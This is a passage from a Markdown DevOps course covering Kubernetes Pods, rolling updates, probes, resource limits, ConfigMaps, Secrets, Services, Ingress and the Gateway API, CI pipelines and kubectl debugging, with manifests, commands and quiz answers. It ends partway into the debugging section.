1. **Change the label**: `kubectl label pod <pod> app=orders-api-quarantine --overwrite`.
2. **The Service** selects Pods by label. The Pod no longer matches, so it leaves the EndpointSlice and gets no new requests.
3. **The ReplicaSet** also selects by label. It now counts five Pods instead of six and creates a replacement.
4. **The strange Pod keeps running**, because no controller owns it any more. You can take a heap dump, read `/proc`, or attach a debug container as long as you like. Delete it by hand when you are finished.
5. **What this shows**: Kubernetes objects are not nested in each other. They are connected only by labels and by controllers that keep counting.

```bash
kubectl label pod orders-api-5ff67cf47f-87mds app=orders-api-quarantine --overwrite
# pod/orders-api-5ff67cf47f-87mds labeled

kubectl get pods -L app
# NAME                          READY   STATUS    RESTARTS   AGE   APP
# orders-api-5ff67cf47f-6bzbm   1/1     Running   0          5s    orders-api
# orders-api-5ff67cf47f-87mds   1/1     Running   0          8m    orders-api-quarantine
# orders-api-5ff67cf47f-8xwql   1/1     Running   0          8m    orders-api
```

> **Interactive animation:** `q-9-quarantine-pod`

<a id="10-pods-deployments"></a>

## 10. Pods, Deployments & Rolling Updates

### Theory

- **Pod** `smallest deployable unit` <!-- good -->
- **Deployment** `manages ReplicaSets & rollouts` <!-- great -->
- **Rollback** `kubectl rollout undo` <!-- great -->

A **Pod** is the smallest thing Kubernetes schedules — typically one application container (plus an optional helper sidecar like a log shipper or proxy) sharing one IP address, one `localhost`, and shared volumes. You almost never create a bare Pod directly, because a bare Pod is never recreated if its node dies.

Instead, you write a **Deployment**. A Deployment owns a **ReplicaSet** (which keeps `N` identical Pods alive) and orchestrates zero-downtime **Rolling Updates**: when you change the container image, the Deployment creates a *new* ReplicaSet, scales it up gradually (`maxSurge`), waits for each new Pod to pass its readiness probe, and only then terminates old Pods (`maxUnavailable`).

> **Diagram:** `rollout-two-replicasets` — Mid-Rollout: One Deployment, Two ReplicaSets, Still 4 Ready Pods. `replicas: 4`, `maxSurge: 1`, `maxUnavailable: 0`: Deployment → old ReplicaSet with 3 ready Pods, new ReplicaSet with 1 ready and 1 starting Pod → 4 Pods ready, 5 in total.

> **Analogy** 🚌
>
> **Picture it — swapping buses on a live route**
>
> You never pull all three old buses off the road at once to swap in new ones. You bring one new bus onto the route, verify its doors open and passengers can board (readiness probe), and only then retire one old bus — repeating until the whole fleet is upgraded.

> **Interactive animation:** `rollout` — rendered by the page script in the HTML version.

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: orders-api
spec:
  replicas: 4
  revisionHistoryLimit: 5
  progressDeadlineSeconds: 300   # Report the rollout as failed after 5 min without progress
  strategy:
    type: RollingUpdate
    rollingUpdate:
      maxSurge: 1           # Allow up to 5 pods during rollout
      maxUnavailable: 0     # Never drop below 4 ready pods
  selector:
    matchLabels:
      app: orders-api
  template:
    metadata:
      labels:
        app: orders-api
    spec:
      terminationGracePeriodSeconds: 30
      containers:
        - name: api
          image: ghcr.io/acme/orders@sha256:9f2c8b1a...
          ports:
            - containerPort: 8000
```

```bash
# Watch rollout progress and check revision history
kubectl rollout history deployment/orders-api
# REVISION  CHANGE-CAUSE
# 1         <none>
# 2         <none>

# Instant rollback to the previous ReplicaSet if errors spike
kubectl rollout undo deployment/orders-api
# deployment.apps/orders-api rolled back
```

#### When to Use It & How to Approach Problems with It

1. **A service that must keep running?** Use a Deployment, not a bare Pod.
2. **Before a rollout:** work out the Pod count from `maxSurge` and `maxUnavailable`. Surge rounds up, unavailable rounds down.
3. **Changing an API or a schema?** Old and new Pods serve together, so both versions must work.
4. **A new release is bad?** Run `kubectl rollout undo` first, then look for the cause.

- **Strength — zero-downtime deploys and instant rollbacks** Keeping `maxUnavailable: 0` and retaining old ReplicaSets makes both forward rollouts and rollbacks fast and safe.
- **Weakness — two versions run side-by-side during rollouts** Because v1 and v2 serve traffic simultaneously during a rolling update, APIs and database schemas must stay backward-compatible across adjacent versions.

> **Warning**
>
> **Pods are cattle, not pets.** Never SSH into a Pod to patch code or store local files inside it — Kubernetes can evict and replace any Pod at any moment.

### Questions

1. Find the Pod limit during a rollout and what a stuck Pod does

With `replicas: 4`, `maxSurge: 1`, and `maxUnavailable: 0`, what is the maximum number of Pods running during a rolling update, and what happens if the first new Pod never becomes Ready?

#### 1. Apply Surge and Unavailable Bounds **At most 5 Pods**

The Deployment controller allows at most `4 + 1 = 5` Pods: four old Ready Pods plus one new Pod that is starting. (Old Pods that are already *terminating* are not counted, so for a short time the node can hold a few more. Leave some spare room.) If the new Pod never becomes Ready, the rollout **freezes right there**: Kubernetes does not remove any of the four healthy old Pods, so users notice nothing. After `progressDeadlineSeconds` (default 600) the Deployment gets the condition `Progressing=False` and `kubectl rollout status` ends with an error, which is what makes your pipeline fail. Kubernetes does **not** roll back by itself.

```python
replicas, max_surge, max_unavail = 4, 1, 0
max_total = replicas + max_surge
min_ready = replicas - max_unavail
print(f"Max pods: {max_total}, Min ready: {min_ready}")   # Max pods: 5, Min ready: 4
```

2. Work out the default rollout limits for 4, 10 and 1 replicas

You wrote no `strategy` block at all, so the defaults `maxSurge: 25%` and `maxUnavailable: 25%` apply. How many Pods can be missing and how many can be extra during a rollout with 4 replicas, with 10 replicas, and with 1 replica?

#### 1. Round Surge Up, Unavailable Down **Small sets feel rounding most**

1. **The rounding rule**: `maxSurge` is rounded **up**, `maxUnavailable` is rounded **down**.
2. **4 replicas**: 1 extra and 1 missing. For a moment only three Pods serve traffic: 75% of your capacity.
3. **10 replicas**: 2.5 becomes 3 extra and 2 missing, so 8 Pods must always be available.
4. **1 replica**: 0.25 becomes 1 extra and 0 missing. The new Pod must be Ready before the old one goes, so even one replica rolls without a gap (but it does not survive a node failure).
5. **When it matters**: with 25% missing, a service that runs at 85% load in peak time is overloaded during every deploy. For user-facing services set `maxUnavailable: 0`.

```javascript
const limits = (replicas, surgePct = 25, unavailablePct = 25) => {
  const surge = Math.ceil((replicas * surgePct) / 100);
  const unavailable = Math.floor((replicas * unavailablePct) / 100);
  return { maxPods: replicas + surge, minAvailable: replicas - unavailable };
};

for (const n of [1, 4, 10]) console.log(n, limits(n));
// 1 { maxPods: 2, minAvailable: 1 }
// 4 { maxPods: 5, minAvailable: 3 }
// 10 { maxPods: 13, minAvailable: 8 }
```

```bash
kubectl rollout status deployment/orders-api
# Waiting for deployment "orders-api" rollout to finish: 1 out of 2 new replicas have been updated...
# error: deployment "orders-api" exceeded its progress deadline
kubectl get pods -l app=orders-api
# NAME                          READY   STATUS             RESTARTS   AGE
# orders-api-5dbd6557bb-xvsnb   0/1     ImagePullBackOff   0          30s
# orders-api-5ff67cf47f-87mds   1/1     Running            0          79s
# orders-api-5ff67cf47f-8xwql   1/1     Running            0          79s
```

> **Interactive animation:** `q-10-rollout-rounding`

<a id="11-probes-resources"></a>

## 11. Probes, Requests, Limits & OOMKilled

### Theory

- **Readiness** `can it take traffic?` <!-- great -->
- **Liveness** `is it deadlocked?` <!-- good -->
- **Requests** `scheduler guarantee` <!-- great -->
- **Memory limit** `exceed = Exit 137` <!-- bad -->

Most "our Kubernetes deploy dropped traffic" incidents come from missing or misconfigured **probes** and **resource limits**:

1. **Readiness probe**: Tells the Service whether this Pod is ready to receive requests. Failing readiness *removes the Pod from the load balancer* without killing it.
2. **Liveness probe**: Tells the `kubelet` whether the process is wedged or deadlocked. Failing liveness *restarts the container*.
3. **Startup probe**: Gives slow-booting apps (JVM, ML models) extra time before liveness starts checking.
4. **Requests vs Limits**: **Requests** are what the scheduler reserves on a node (guaranteed minimum). **Limits** are the hard ceiling: hitting a **CPU limit** *throttles* (slows down) your app; hitting a **memory limit** triggers the Linux OOM killer and immediately terminates your container with **Exit Code 137 (`OOMKilled`)**.

> **Analogy** 🩺
>
> **Picture it — a restaurant host vs a paramedic**
>
> A **readiness probe** is the host at the front desk: "This table is still being cleaned — seat new guests at another table for now." A **liveness probe** is a paramedic: "This kitchen has caught fire — shut it down and restart." Never put a database check inside a liveness probe, or a 5-second database blip will cause Kubernetes to restart your entire fleet at once!

> **Interactive animation:** `probes` — rendered by the page script in the HTML version.

> **Diagram:** `requests-limits` — The scheduler looks at requests, the kernel at limits. One container on a scale of 0–512 MiB: request 256 (reserved), usage 310 (allowed, first in line for eviction), limit 512 (OOM kill, exit 137).

> **Interactive animation:** `resources-qos` — rendered by the page script in the HTML version.

```yaml
containers:
  - name: api
    image: ghcr.io/acme/api:1.4.2
    ports:
      - containerPort: 8000
    resources:
      requests:
        cpu: "250m"         # 0.25 CPU core reserved by the scheduler
        memory: "256Mi"     # 256 MiB reserved on node
      limits:
        memory: "512Mi"     # Hard cap: exceeding triggers OOMKilled (Exit 137)
    startupProbe:
      httpGet: { path: /healthz, port: 8000 }
      failureThreshold: 30
      periodSeconds: 2      # Up to 60s to finish booting
    readinessProbe:
      httpGet: { path: /readyz, port: 8000 }
      periodSeconds: 5
      failureThreshold: 2
    livenessProbe:
      httpGet: { path: /healthz, port: 8000 }
      periodSeconds: 10
      failureThreshold: 3
```

```bash
# Confirm whether a restarted pod was OOMKilled
kubectl describe pod orders-api-7f9b6c-x2k9p | grep -A 5 "Last State"
#     Last State:     Terminated
#       Reason:       OOMKilled
#       Exit Code:    137
#       Started:      Tue, 08 Dec 2026 10:12:04 +0000
#       Finished:     Tue, 08 Dec 2026 10:19:41 +0000
```

#### When to Use It & How to Approach Problems with It

1. **Can the Pod take traffic?** That is readiness. **Is the process stuck?** That is liveness.
2. **Tempted to check the database in liveness?** Do not. A short outage would restart every Pod.
3. **A slow app restarts forever?** Give the startup probe more time than the slowest start.
4. **Exit 137 with `OOMKilled`?** Compare real memory use with the limit. To read the Pod's events, see [topic 14](#14-kubectl-debugging).

- **Strength — safe rollouts and predictable bin-packing** Accurate probes prevent traffic from hitting half-booted pods, and accurate requests let the cluster pack workloads without starving neighbours.
- **Weakness — aggressive CPU limits cause tail-latency spikes** Setting low CPU limits (`cpu: 500m`) throttles bursty apps (GC pauses, TLS handshakes) even when the node has spare CPU. Many teams set CPU *requests* without CPU *limits*, while always setting *both* memory requests and limits.

> **Warning**
>
> **Never check downstream dependencies (Postgres, Redis, third-party APIs) in a `livenessProbe`.** If Postgres blips for 10 seconds, every Pod fails liveness, Kubernetes restarts your whole fleet simultaneously, and when Postgres recovers it gets crushed by a thundering herd of cold starts.

#### Changing CPU and memory without a restart

Until recently, new `requests` or `limits` always meant a new Pod. Since Kubernetes 1.35 the **in-place resize** is stable: you change the resources of a *running* Pod and the kubelet adjusts the cgroup.

1. **What it is good for**: give a Pod that is close to its memory limit more room during an incident, or give a database a larger CPU share at peak time, without losing connections.
2. **What it does not do**: it changes this one Pod. The next Pod from the Deployment has the old values, so put the same change into Git as well.
3. **It can be refused**: if the node has no room, the Pod shows the condition `PodResizePending` with the reason `Deferred` (try again later) or `Infeasible` (can never work here).
4. **Your runtime may not notice**: a JVM that chose its heap size at start does not use the new memory. Set `resizePolicy` to `RestartContainer` for memory in that case.

```bash
kubectl patch pod orders-api-5ff67cf47f-87mds --subresource resize --patch \
  '{"spec":{"containers":[{"name":"api","resources":{"requests":{"memory":"256Mi"},"limits":{"memory":"768Mi"}}}]}}'
# pod/orders-api-5ff67cf47f-87mds patched

kubectl get pod orders-api-5ff67cf47f-87mds \
  -o jsonpath='{.status.containerStatuses[0].restartCount} {.status.containerStatuses[0].resources.limits}'
# 0 {"memory":"768Mi"}
```

### Questions

1. How should `/healthz` and `/readyz` differ in your code?

What is the difference between `/healthz` (liveness) and `/readyz` (readiness) in your application code?

#### 1. Separate Liveness from Readiness **Restart versus remove from traffic**

`/healthz` should be cheap and local: it returns `200 OK` if the event loop / process itself is alive and not deadlocked. `/readyz` returns `200 OK` only when the app has finished warming caches, loaded config, opened its first database connection, and is *not* currently draining after `SIGTERM`. Returning `503` from `/readyz` takes the Pod out of rotation without restarting it.

Be careful with checking a *shared* database on every readiness call. If the database is down, every replica becomes "not ready" at the same moment, the Service has no endpoints, and users get a plain connection error instead of your friendly error page or the parts of the site that work without the database. A common middle way: check dependencies until the app was ready once, then report only problems of this Pod itself.

```javascript
const state = { everReady: false, draining: false };
let dbReachable = false;
const pingDatabase = () => dbReachable;

const healthz = () => 200;                       // the process can answer, nothing else
const readyz = () => {
  if (state.draining) return 503;                // set by the SIGTERM handler
  if (!state.everReady) state.everReady = pingDatabase();
  return state.everReady ? 200 : 503;            // later database problems do not remove all Pods
};

console.log("starting:", healthz(), readyz());   // starting: 200 503
dbReachable = true;
console.log("warm:", healthz(), readyz());       // warm: 200 200
dbReachable = false;
console.log("db down:", healthz(), readyz());    // db down: 200 200
state.draining = true;
console.log("draining:", healthz(), readyz());   // draining: 200 503
```

```python
state = {"booted": True, "draining": False, "db_ok": False}

def healthz():
    return 200 if state["booted"] else 500

def readyz():
    if state["draining"] or not state["db_ok"]:
        return 503
    return 200

print("Liveness /healthz:", healthz())    # Liveness /healthz: 200
print("Readiness /readyz:", readyz())     # Readiness /readyz: 503
```

2. A slow-starting Java service restarts forever. What is wrong?

A Java service needs about 70 seconds to start. Its probes are: `startupProbe` with `periodSeconds: 2` and `failureThreshold: 30`, and a `livenessProbe` with the defaults. The Pod restarts forever, although the application log shows no error, only the start-up messages again and again. What is wrong, and why is a longer `initialDelaySeconds` on the liveness probe the weaker fix?

#### 1. Size the Startup Probe Budget **60 s budget, 70 s start**

1. **Do the arithmetic**: the startup probe allows `30 × 2 = 60` seconds. The app needs 70. After 60 seconds the kubelet kills the container, and the next start is not faster.
2. **How you see it**: `kubectl describe pod` shows `Startup probe failed` followed by `Container api failed startup probe, will be restarted`. The exit code is 137 or 143, not an application error.
3. **Fix**: raise the threshold with a margin for slow days, for example `failureThreshold: 60` (120 seconds). The probe ends as soon as it succeeds once, so a large value costs nothing on a fast start.
4. **Why not `initialDelaySeconds`**: that is a *fixed* wait. With 90 seconds, a Pod that starts in 40 is not watched for another 50, and on a slow node 90 may still be too short. The startup probe adapts, the delay does not.

```javascript
const budget = ({ periodSeconds, failureThreshold }) => periodSeconds * failureThreshold;
const startSeconds = 70;

for (const p of [{ periodSeconds: 2, failureThreshold: 30 }, { periodSeconds: 2, failureThreshold: 60 }]) {
  const b = budget(p);
  console.log(`${b}s budget:`, b > startSeconds ? "starts" : "killed again and again");
}
// 60s budget: killed again and again
// 120s budget: starts
```

> **Interactive animation:** `q-11-startup-budget`

<a id="12-k8s-config-networking"></a>

## 12. ConfigMaps, Secrets, Services & Ingress

### Theory

- **ConfigMap** `non-sensitive config` <!-- good -->
- **Secret** `base64, NOT encrypted` <!-- ok -->
- **Service** `stable DNS + load balancer` <!-- great -->
- **Gateway API / Ingress** `HTTP host/path routing + TLS` <!-- great -->

Because images are immutable, you inject environment-specific settings at runtime via **ConfigMaps** (plain key-value settings or config files) and **Secrets** (API keys, DB passwords, TLS certs). Note that Kubernetes `Secret` YAML is only *base64-encoded*, not encrypted — never commit raw `Secret` YAML to Git.

Because Pods get a brand-new IP address every time they restart, no service ever calls a Pod IP directly. A **Service** (`ClusterIP`) gives a group of matching Pods one stable virtual IP and internal DNS name (`orders-api.prod.svc.cluster.local`), automatically tracking only **Ready** Pods via `EndpointSlice` objects. To bring HTTP/HTTPS traffic from the internet into the cluster, an **Ingress** or its successor, the **Gateway API**, terminates TLS and routes by hostname and URL path to the right Service. Both are only *descriptions*; a controller that you install does the real work.

> **Analogy** ☎️
>
> **Picture it — a company switchboard and receptionist**
>
> Individual employees (Pods) move desks every week. A **Service** is the department's internal phone extension (`billing`) that always rings whoever is currently at their desk and ready to talk. An **Ingress** is the building receptionist who takes outside visitors (`https://api.acme.com/orders`) and directs them to the right department extension.

> **Interactive animation:** `config-update` — rendered by the page script in the HTML version.

> **Interactive animation:** `k8s-networking` — rendered by the page script in the HTML version.

```yaml
# Service + Ingress: route external HTTP traffic to Ready pods on port 8000
apiVersion: v1
kind: Service
metadata:
  name: orders-api
spec:
  selector:
    app: orders-api
  ports:
    - port: 80
      targetPort: 8000

#### When to Use It & How to Approach Problems with It

1. **A setting differs per environment?** Put it in a ConfigMap, or in a Secret if it is sensitive. Never commit raw Secret YAML.
2. **ConfigMap changed but the app did not?** Environment variables are read at start. Restart the Pods.
3. **A Service refuses connections?** Check its endpoints first, then `targetPort`.
4. **Traffic from outside the cluster?** Use an Ingress or the Gateway API, and check that a controller is installed.

---
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: orders-ingress
spec:
  ingressClassName: traefik      # the controller that is installed in your cluster
  rules:
    - host: api.acme.com
      http:
        paths:
          - path: /orders
            pathType: Prefix
            backend:
              service:
                name: orders-api
                port:
                  number: 80
```

```bash
# Check that your Service actually matched Ready pods (<unset> = no Pod matches the selector)
kubectl get endpointslices -l kubernetes.io/service-name=orders-api
# NAME               ADDRESSTYPE   PORTS   ENDPOINTS                AGE
# orders-api-cv95r   IPv4          8000    10.244.1.14,10.244.2.9   4d
# "kubectl get endpoints" still works, but prints a deprecation warning since 1.33

# Injecting ConfigMap & Secret keys into a container via envFrom or valueFrom
kubectl create configmap api-config --from-literal=LOG_LEVEL=info --dry-run=client -o yaml | head -6
# apiVersion: v1
# data:
#   LOG_LEVEL: info
# kind: ConfigMap
# metadata:
#   name: api-config
```

- **Strength — decoupled config and zero-config service discovery** Apps simply call `http://orders-api` inside the same namespace without hardcoding IPs or maintaining custom load-balancer lists.
- **Weakness — `env` updates do not hot-reload** Updating a ConfigMap or Secret does *not* update environment variables in already-running Pods; you must trigger a rolling restart (or mount as a volume and reload in app code).

> **Warning**
>
> **A `Service` returning `Connection refused` or `503` often has no endpoints.** Check `kubectl get endpointslices -l kubernetes.io/service-name=<service>` first. If the list is empty, the Service's `selector` does not match the Pod labels, or every Pod is failing its `readinessProbe`. If it is not empty, compare `targetPort` with the port the app really listens on.

#### Gateway API — the successor of Ingress

For years the most used Ingress controller was the community project **ingress-nginx**. It was **retired in March 2026**: existing installations keep running, but there are no more releases and no more security fixes. If `kubectl get pods -A -l app.kubernetes.io/name=ingress-nginx` finds something in your cluster, plan the move. (F5's own "NGINX Ingress Controller" is a different product and continues.)

You have two ways out: another Ingress controller (Traefik, HAProxy, Contour, your cloud's own), or the **Gateway API**, which is where all new development happens. The Ingress API itself stays, but it is frozen. The Gateway API splits one object into three, so each team owns its part:

1. **GatewayClass** — which controller implementation is used. Installed by the platform team or the cloud provider.
2. **Gateway** — one entry point: ports, hostnames, TLS certificate. Owned by the platform team.
3. **HTTPRoute** — which path goes to which Service. Owned by you, in your namespace, next to your Deployment. Header matching, redirects, and traffic weights are normal fields here; with Ingress they were annotations that every controller spelled differently.

> **Diagram:** `gateway-roles` — From the internet to a Pod with the Gateway API. Client → Gateway (platform team: port 443, certificate) → HTTPRoute (app team: `/orders`) → Service `orders-api` → EndpointSlice → Ready Pods.

```yaml
apiVersion: gateway.networking.k8s.io/v1
kind: Gateway
metadata:
  name: public
  namespace: infra
spec:
  gatewayClassName: example-class     # comes from the controller you installed
  listeners:
    - name: https
      port: 443
      protocol: HTTPS
      hostname: api.acme.com
      tls:
        certificateRefs:
          - name: api-acme-com-tls
      allowedRoutes:
        namespaces:
          from: All
---
apiVersion: gateway.networking.k8s.io/v1
kind: HTTPRoute
metadata:
  name: orders
  namespace: prod
spec:
  parentRefs:
    - name: public
      namespace: infra
  hostnames: ["api.acme.com"]
  rules:
    - matches:
        - path: { type: PathPrefix, value: /orders }
      backendRefs:
        - name: orders-api
          port: 80
```

For the migration, the official tool `ingress2gateway` translates existing Ingress objects and their ingress-nginx annotations and lists what it could not translate. Read that list: ingress-nginx had surprising defaults (for example, regular expression paths ignore upper and lower case), and a route that depended on one of them changes its behaviour.

### Questions

1. A ConfigMap changed, but Pods still see the old value. Why?

You updated a ConfigMap key `FEATURE_TIMEOUT_MS` from `2000` to `5000` with `kubectl apply`, but your Python pods still see `2000` in `os.environ`. Why?

#### 1. Restart Pods to Reload Environment **Read once at startup**

Linux processes inherit environment variables once at process startup; the kernel never mutates a running process's `environ` when a Kubernetes ConfigMap changes. To pick up the new value, roll the Deployment (`kubectl rollout restart deployment/orders-api`), or use a tool like Kustomize `configMapGenerator` which appends a content hash to the ConfigMap name so every config edit automatically triggers a rolling update.

```javascript
const encoded = Buffer.from("super-secret-token").toString("base64");
console.log("Base64 in YAML:", encoded);                                       // Base64 in YAML: c3VwZXItc2VjcmV0LXRva2Vu
console.log("Decoded value:", Buffer.from(encoded, "base64").toString());      // Decoded value: super-secret-token
// No key was needed: base64 is a way of writing bytes, not a protection
```

```python
import base64

encoded = base64.b64encode(b"super-secret-token").decode()
decoded = base64.b64decode(encoded).decode()
print("Base64 in YAML:", encoded)   # Base64 in YAML: c3VwZXItc2VjcmV0LXRva2Vu
print("Decoded value:", decoded)    # Decoded value: super-secret-token
```

2. Two Services refuse connections. Find both bugs

Two teams report the same symptom: `wget http://<service>` from another Pod says `Connection refused`. All Pods of both Services are `1/1 Running`. Below is what you see. Find both bugs.

```text
NAME              ADDRESSTYPE   PORTS     ENDPOINTS
invoices-2t5z7    IPv4          8080      10.42.0.52,10.42.0.63
shipping-sxhqd    IPv4          <unset>   <unset>
```

#### 1. Check Endpoints Before Ports **Bad selector, wrong port**

1. **`shipping` has no endpoints at all.** The Pods are Ready, so readiness is not the problem; the *selector* is. A typical cause is a typo such as `app: shiping` in the Service. With no endpoints, the node rejects the connection immediately.
2. **`invoices` has endpoints**, so the selector is right. The connection reaches a Pod and is refused there: nobody listens on 8080. The `targetPort` is wrong (the app listens on 8000), or the app listens only on `127.0.0.1`.
3. **How to prove it**: go around the Service. `kubectl port-forward pod/<pod> 9000:8000` works, `9000:8080` fails.
4. **How to avoid it**: give the container port a name (`name: http`) and write `targetPort: http` in the Service. Then there is only one place with the number.

```bash
# 1. Which labels does the Service want, and which Pods have them?
kubectl get service shipping -o jsonpath='{.spec.selector}'
# {"app":"shiping"}
kubectl get pods -l app=shiping
# No resources found in prod namespace.

# 2. On which port does the process really listen? (debug container, see topic 14)
kubectl debug -it pod/invoices-6f9c7d5b8-x2k9p --image=busybox:1.37 --target=api -- netstat -tln
# Proto Recv-Q Send-Q Local Address           Foreign Address         State
# tcp        0      0 0.0.0.0:8000            0.0.0.0:*               LISTEN
```

> **Interactive animation:** `q-12-refused-services`

<a id="unit-4"></a>

## Unit 4 — Shipping & Debugging Basics

How your code passes automated CI gates, how to diagnose broken Pods in minutes with `kubectl`, and how to emit logs and metrics that actually help you at 2 AM.

<a id="13-ci-pipelines"></a>

## 13. Continuous Integration — The Gate on `main`

### Theory

- **Target runtime** `< 10 minutes` <!-- great -->
- **Order** `lint → unit → build → integration` <!-- great -->
- **Rule** `green main always` <!-- great -->

**Continuous Integration (CI)** is the automated quality gate that runs on every pull request and every merge to `main`. Its job is to answer one question as quickly as possible: *"If we merge this commit right now, does the project still lint, compile, pass tests, and build a valid image?"*

Fast feedback is the secret to useful CI. Order stages from fastest and cheapest to slowest: lint and type-checks first (15 seconds), unit tests next (1 minute), then container build and integration tests. Cache dependencies (`pip`, `npm`, Docker BuildKit layers) so CI doesn't re-download the internet on every commit.

> **Diagram:** `ci-fail-fast` — A Lint Error Costs 15 Seconds When Lint Runs First. Fastest first: a failing lint is red after 15 s. Slowest first: integration → build → unit → lint, red after about 8 min (build and integration times are examples).

> **Analogy** 🛂
>
> **Picture it — airport security lanes**
>
> You check boarding passes (lint/typecheck) in 5 seconds before putting bags through the X-ray (unit tests) and doing secondary screening (integration tests). Catching an expired pass at the front of the line saves everyone 20 minutes.

> **Interactive animation:** `ci-pipeline` — rendered by the page script in the HTML version.

```yaml
# .github/workflows/ci.yml — fast, cached PR gate
name: CI
on:
  pull_request:
  push:
    branches: [main]

jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: "3.14"
          cache: "pip"
      - run: pip install -r requirements.txt
      - run: ruff check .
      - run: pytest -q
```

```bash
# Run the exact same checks locally before pushing so CI stays green
ruff check . && pytest -q
# All checks passed!
# 42 passed in 1.18s
```

#### When to Use It & How to Approach Problems with It

1. **Every merge to `main` needs a gate.** Run lint first, then unit tests, then build and integration tests.
2. **The pipeline is too slow?** Find the slowest job, then cache, run in parallel or move slow work later.
3. **Tests fail only on pull requests from forks?** Secrets are withheld on purpose. Do not hand them to forks.
4. **A flaky test?** Quarantine or fix it at once. More ways to shape the gate are in [topic 29](#29-ci-architecture).

- **Strength — catches regressions while context is fresh** A failure 2 minutes after you push is effortless to fix; the same failure found 3 weeks later during release prep is a forensic investigation.
- **Weakness — flaky tests destroy trust** If developers learn to click "Re-run failed jobs" until a flaky test turns green, CI stops being a gate and becomes a slot machine. Quarantine or fix flaky tests immediately.

> **Warning**
>
> **Never skip CI checks with `--no-verify` or admin override to "ship a quick hotfix".** Hotfixes written under stress are statistically the *most* likely commits to contain a typo or syntax error.

### Questions

1. Shorten a 38-minute CI pipeline without losing test coverage

Your team's CI pipeline takes 38 minutes per pull request, so developers batch huge PRs and stop running tests early. Which three changes shorten it most without losing test coverage?

#### 1. Parallelize, Cache and Defer **Slowest job sets the time**

1. **Fail fast and run in parallel**: split lint, unit tests, and frontend/backend suites into parallel jobs so total wall-clock time equals the slowest single job, not the sum.
2. **Cache dependencies and Docker layers**: enable GitHub Actions dependency caching and BuildKit registry cache (`cache-from` / `cache-to`).
3. **Move slow end-to-end tests off the inner loop**: keep fast, deterministic unit and contract tests on every push, and run heavy browser/E2E suites on merge queues or nightly schedules.

```javascript
// Each job starts when everything it needs is finished: the total is the longest path
const jobs = {
  lint: { mins: 1, needs: [] },
  unit: { mins: 4, needs: ["lint"] },
  build: { mins: 5, needs: ["lint"] },
  integration: { mins: 8, needs: ["build"] },
};
const finish = (name) => jobs[name].mins + Math.max(0, ...jobs[name].needs.map(finish));

const sequential = Object.values(jobs).reduce((sum, j) => sum + j.mins, 0);
const parallel = Math.max(...Object.keys(jobs).map(finish));
console.log(`Sequential: ${sequential}m, parallel: ${parallel}m`);   // Sequential: 18m, parallel: 14m
// Making "unit" faster would change nothing: it is not on the longest path (lint -> build -> integration)
```

```python
stages_mins = {"lint": 1, "unit": 4, "build": 5, "integration": 8}
sequential = sum(stages_mins.values())
parallel_after_lint = stages_mins["lint"] + max(stages_mins["unit"], stages_mins["build"]) + stages_mins["integration"]
print(f"Sequential: {sequential}m, Parallelized: {parallel_after_lint}m")
# Sequential: 18m, Parallelized: 14m
```

> **Interactive animation:** `q-13-critical-path`

2. Tests fail only on pull requests from forks. What must you refuse?

CI is green for everyone in your team. A contributor from outside opens a pull request from a fork, and the integration tests fail with `401 Unauthorized` from the payment sandbox. The same commit on a branch in your repository is green. What is different, and which "quick fix" must you refuse?

#### 1. Keep Secrets Away from Forks **Empty secret, 401 on purpose**

1. **Forks get no secrets.** For a `pull_request` run from a fork, GitHub gives a read-only token and passes no repository secrets. `${{ secrets.SANDBOX_KEY }}` is an empty string, so the sandbox answers 401.
2. **This is on purpose.** The workflow runs code that a stranger wrote. With secrets available, one line in a test file could send them away.
3. **The quick fix to refuse**: changing the trigger to `pull_request_target` and checking out the fork's code. That trigger has secrets *and* a token that can write, so you would run the stranger's code with your keys ([topic 30](#30-github-actions-deep) shows this attack).
4. **Good fixes**: skip the tests that need a key when the secret is missing and say so in the log; use a fake payment server for pull requests; run the full suite after a maintainer has reviewed the code, or on the merge queue ([topic 29](#29-ci-architecture)).

```javascript
const planTests = (env) => {
  const key = env.SANDBOX_KEY ?? "";
  if (key === "") return { run: ["unit", "integration-with-fake"], skipped: ["sandbox (no key: PR from a fork)"] };
  return { run: ["unit", "integration-with-fake", "sandbox"], skipped: [] };
};

console.log(planTests({ SANDBOX_KEY: "" }));
// { run: [ 'unit', 'integration-with-fake' ], skipped: [ 'sandbox (no key: PR from a fork)' ] }
console.log(planTests({ SANDBOX_KEY: "set" }).run.length);   // 3
```

<a id="14-kubectl-debugging"></a>

## 14. `kubectl` & Debugging Failing Pods

### Theory

- **First command** `kubectl get pods` <!-- great -->
- **Why it failed** `kubectl describe pod` <!-- great -->
- **App output** `kubectl logs --previous` <!-- great -->

When a deploy breaks in Kubernetes, 95% of developer debugging comes down to **four `kubectl` commands** and **five failure states**:

1. **`Pending`**: The scheduler could not place the Pod on any node (insufficient CPU/memory requests, unbound PVC, or taint/affinity mismatch). Look at the `Events` section of `kubectl describe pod`.
2. **`ImagePullBackOff`**: The `kubelet` could not pull the container image (typo in image name/tag, private registry missing `imagePullSecret`, or deleted tag).
3. **`CreateContainerConfigError`**: The image is there, but the container cannot be configured. Almost always a ConfigMap or Secret (or one key in it) that does not exist in this namespace. The event names it: `Error: secret "stripe" not found`.
4. **`CrashLoopBackOff`**: The container starts and exits again and again (missing env var, syntax error, failed DB connection, or `OOMKilled` Exit 137). The kubelet waits longer before each restart: 10 s, 20 s, 40 s … up to 5 minutes. Run `kubectl logs <pod> --previous` to see the output of the run that crashed.
5. **Pod is `Running` but users get `502` / `503`**: Either the readiness probe is failing (`0/1 READY`), the Service has no endpoints because the selector does not match, the `targetPort` is wrong, or the container listens on `127.0.0.1` instead of `0.0.0.0`.

> **Diagram:** `debug-by-status` — The STATUS Column Picks Your Next kubectl Command. `kubectl get pods` → `Pending`, `ImagePullBackOff`, `CreateContainerConfigError`: `describe pod` events → `CrashLoopBackOff`: `logs --previous` → `Running` but 502/503: `get endpointslices`.

> **Analogy** 🔍
>
> **Picture it — a doctor's triage order**
>
> Check vital signs first (`get pods`), read the chart and recent events (`describe pod`), listen to the patient's last words (`logs --previous`), and only then run a live diagnostic (`exec` or `port-forward`).

> **Interactive animation:** `kubectl-debug` — rendered by the page script in the HTML version.

```bash
# 1. Spot the failing pod and its READY / STATUS / RESTARTS columns
kubectl get pods -n prod
# NAME                          READY   STATUS             RESTARTS      AGE
